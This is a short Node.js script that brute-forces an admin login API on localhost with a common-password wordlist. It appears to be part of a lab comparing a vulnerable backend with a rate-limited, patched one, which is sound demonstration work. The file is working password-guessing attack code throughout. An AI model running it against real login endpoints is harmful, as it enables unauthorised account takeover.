const axios = require('axios');

// TARGET CONFIGURATION
const API_URL = 'http://localhost:3000/api/admin/login'; // Vulnerable Backend
// const API_URL = 'http://localhost:3001/api/admin/login'; // Patched Backend (Uncomment to test)

const USERNAME = 'admin';
const WORDLIST = [
    '123456', 'password', 'admin', 'welcome', 'root', 'user', 'guest',
    '111111', 'admin12', 'secret', 'admin123'
];

async function attack() {
    console.log(`[BRUTE FORCE] Starting attack on ${API_URL}`);
    console.log(`[TARGET] User: ${USERNAME}`);
    console.log("------------------------------------------------");

    for (const password of WORDLIST) {
        try {
            process.stdout.write(`Trying password: '${password}' ... `);
            const start = Date.now();

            const res = await axios.post(API_URL, {
                username: USERNAME,
                password: password
            });

            const duration = Date.now() - start;

            if (res.data.success) {
                console.log(`[SUCCESS] Found password! (${duration}ms)`);
                console.log(">>> PASSWORD IS: " + password);
                return;
            }

        } catch (err) {
            const duration = Date.now() - Date.now(); // approximately 0 or minimal
            if (err.response) {
                if (err.response.status === 401) {
                    console.log(`[FAILED] (Status 401)`);
                } else if (err.response.status === 429) {
                    console.log(`[BLOCKED] Rate Limit Hit! (Status 429)`);
                    console.log("The server has blocked further attempts.");
                    return;
                } else {
                    console.log(`[ERROR] Status ${err.response.status}`);
                }
            } else {
                console.log(`[Connection Error] Is the server running?`);
                return;
            }
        }
    }
    console.log("------------------------------------------------");
    console.log("[FINISHED] Password list exhausted.");
}

attack();
